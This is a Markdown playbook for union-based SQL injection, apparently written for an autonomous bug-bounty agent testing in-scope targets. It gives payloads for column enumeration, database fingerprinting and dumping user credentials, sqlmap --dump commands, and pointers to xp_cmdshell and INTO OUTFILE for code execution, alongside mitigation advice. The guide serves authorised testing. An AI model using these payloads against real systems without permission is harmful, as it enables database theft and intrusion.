# Union-Based SQL Injection Testing

**Category:** Web Application
**Sub-Category (if any):** Database Injection
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: SQL injection testing is explicitly permitted; no destructive payloads (DROP, DELETE, UPDATE without WHERE).
- Legal note: [Reference to internal rule]^[Rule-7.6]

## 2. Overview
Union-based SQL injection leverages the `UNION` SQL operator to append an attacker-controlled result set to the legitimate query output, enabling direct retrieval of database contents in the application's HTTP response. This is the fastest and most visually confirming class of SQL injection — if the application renders the query result, an attacker can extract arbitrary data column by column. The technique works against MySQL, PostgreSQL, Microsoft SQL Server, Oracle, and SQLite, though syntax nuances differ per backend. Union injection requires matching the column count and data types of the original query. Successful exploitation yields the entire database schema, user credentials, session tokens, and potentially administrative access.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| sqlmap | v1.8.0 | `pip install sqlmap` | [Link][^sqlmap-source] |
| Burp Suite Professional | v2024.1 | N/A (commercial) | [Link][^burp-source] |
| jq | v1.7 | `apt install jq` or `brew install jq` | [Link][^jq-source] |
| Python 3 | v3.11+ | system package manager | [Link][^python-source] |

## 4. Step-by-Step Procedure

### Phase 1 — Detect Injection Point
1. Identify a parameter reflected in a database-driven response (e.g., product list, user profile, search results).
2. Inject a single quote and observe error or behavioral change:
   ```
   GET /products?id=1'   → 500 error or empty response
   GET /products?id=1'-- - → 200 with valid data (MySQL/MSSQL/PostgreSQL)
   GET /products?id=1'--   → 200 with valid data (MySQL requires space after --)
   GET /products?id=1' AND '1'='1 → 200
   GET /products?id=1' AND '1'='2 → empty/error
   ```

### Phase 2 — Column Enumeration
3. Determine column count using `ORDER BY`:
   ```
   GET /products?id=1 ORDER BY 1-- -
   GET /products?id=1 ORDER BY 2-- -
   ...
   GET /products?id=1 ORDER BY N-- -   (increment until error)
   ```
   The last `N` that returns a valid response is the column count.

4. Alternative: `UNION SELECT` with NULLs:
   ```
   GET /products?id=-1 UNION SELECT NULL-- -
   GET /products?id=-1 UNION SELECT NULL,NULL-- -
   ...
   ```
   Increment nulls until the response is valid. Use `-1` (non-existent ID) to flush the original result set.

### Phase 3 — Database Fingerprinting
5. Determine the database backend via version-specific functions:
   | Database | Version Query | Notes |
   |----------|---------------|-------|
   | **MySQL** | `@@version` or `VERSION()` | `-- -` comment syntax |
   | **PostgreSQL** | `VERSION()` | `--` comment syntax; `CAST(... AS TEXT)` may be needed |
   | **MSSQL** | `@@VERSION` | `--` comment syntax; no trailing space needed |
   | **Oracle** | `SELECT banner FROM v$version` | Requires `FROM dual` in UNION; `--` comment |
   | **SQLite** | `sqlite_version()` | `--` comment syntax |

   Example probing payload:
   ```
   GET /products?id=-1 UNION SELECT @@version,NULL,NULL-- -
   ```

6. Identify the database by error messages as well — MySQL errors include `You have an error in your SQL syntax`, PostgreSQL mentions `ERROR:`, MSSQL shows `Microsoft OLE DB`, Oracle shows `ORA-`.

### Phase 4 — Schema Extraction
7. Enumerate table names (MySQL example):
   ```
   GET /products?id=-1 UNION SELECT TABLE_NAME,NULL,NULL FROM information_schema.TABLES-- -
   ```
8. Enumerate column names from interesting tables:
   ```
   GET /products?id=-1 UNION SELECT COLUMN_NAME,NULL,NULL FROM information_schema.COLUMNS WHERE TABLE_NAME='users'-- -
   ```
9. Extract data:
   ```
   GET /products?id=-1 UNION SELECT CONCAT(username,':',password),NULL,NULL FROM users-- -
   ```

### Database-Specific Syntax

**MySQL:**
```sql
UNION SELECT 1,2,3,group_concat(table_name),5 FROM information_schema.tables-- -
```

**PostgreSQL:**
```sql
UNION SELECT NULL,string_agg(table_name, ',') FROM information_schema.tables--
```

**MSSQL:**
```sql
UNION SELECT NULL,STRING_AGG(table_name, ','),NULL FROM information_schema.tables--
```

**Oracle:**
```sql
UNION SELECT NULL,listagg(table_name, ',') WITHIN GROUP (ORDER BY 1),NULL FROM all_tables--
```

**SQLite:**
```sql
UNION SELECT 1,group_concat(tbl_name),3 FROM sqlite_master WHERE type='table'--
```

### Phase 5 — Automated Extraction (sqlmap)
10. Run sqlmap with union technique:
    ```bash
    sqlmap -u "https://target.com/products?id=1" --technique=U --batch --dump
    ```
11. Target a specific database:
    ```bash
    sqlmap -u "https://target.com/products?id=1" -D target_db --tables --batch
    sqlmap -u "https://target.com/products?id=1" -D target_db -T users --dump --batch
    ```
12. Use request file for authenticated sessions:
    ```bash
    sqlmap -r request.txt --technique=U --dump --batch
    ```

> **Tip:** When manual column enumeration returns no output but no error either, check that the injection point is within a numeric context. For string parameters that are quoted in the query, inject `' UNION SELECT ...` instead of starting with a numeric value. Always use `NULL` for columns whose type you don't yet know to avoid type-mismatch errors.

## 5. Verification & Validation
- The HTTP response body must contain the extracted database content (table names, column values).
- Confirm the data is from the live database, not cached or mocked: insert a distinguishing marker if possible, or extract rows with known values.
- Capture: (a) the raw HTTP request with the injection payload, (b) the HTTP response showing extracted data in-context, (c) sqlmap dump output if automated.
- Verify out-of-band extraction if `UNION` is not visible: use `INTO OUTFILE` (MySQL) or `xp_cmdshell` (MSSQL) with caution and only with explicit permission.

## 6. Impact Assessment
- **CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
- **CVSS v3.1:** 9.1 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N) — Full database read with potential write access.
- **Real-world consequences:** Complete user credential dump, password hash extraction (often crackable), PII exfiltration, session token theft, and in chained attacks — pivoting to RCE via `xp_cmdshell` (MSSQL) or `INTO OUTFILE` (MySQL).

## 7. Mitigation & Defense Recommendations
- **Short-term:** Deploy a WAF rule to block `UNION SELECT` patterns and single-quote anomalies. Review and fix the vulnerable parameter immediately.
- **Long-term:** Use parameterized queries (prepared statements) exclusively. Apply least-privilege database accounts — the application user should never have `SELECT` on `information_schema` or `ALL_TABLES`. Implement output encoding and generic error pages that do not leak SQL errors.

## 8. Rule Mapping
| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.6 | Prove impact beyond technically possible — Demonstrate actual data extraction; a sleeping server (time-based alone without retrieved data) is insufficient. |
| Rule-3.2 | Never theoretical bugs — Automated scanner output without manual verification is not acceptable; confirm each finding with a manual exploit. |

## 9. References
[^1]: OWASP — SQL Injection. https://owasp.org/www-community/attacks/SQL_Injection (accessed 2026-07-06).
[^2]: PortSwigger — SQL Injection Cheat Sheet. https://portswigger.net/web-security/sql-injection/cheat-sheet (accessed 2026-07-06).
[^3]: sqlmap — GitHub Repository. https://github.com/sqlmapproject/sqlmap (accessed 2026-07-06).
[^sqlmap-source]: https://github.com/sqlmapproject/sqlmap (accessed 2026-07-06).
[^burp-source]: https://portswigger.net/burp (accessed 2026-07-06).
[^jq-source]: https://jqlang.github.io/jq/ (accessed 2026-07-06).
[^python-source]: https://www.python.org/ (accessed 2026-07-06).
[^Rule-7.6]: Prove impact — Internal policy requiring demonstrable data extraction in SQLi reports.
[^Rule-3.2]: Never theoretical bugs — Automated findings must be verified manually.
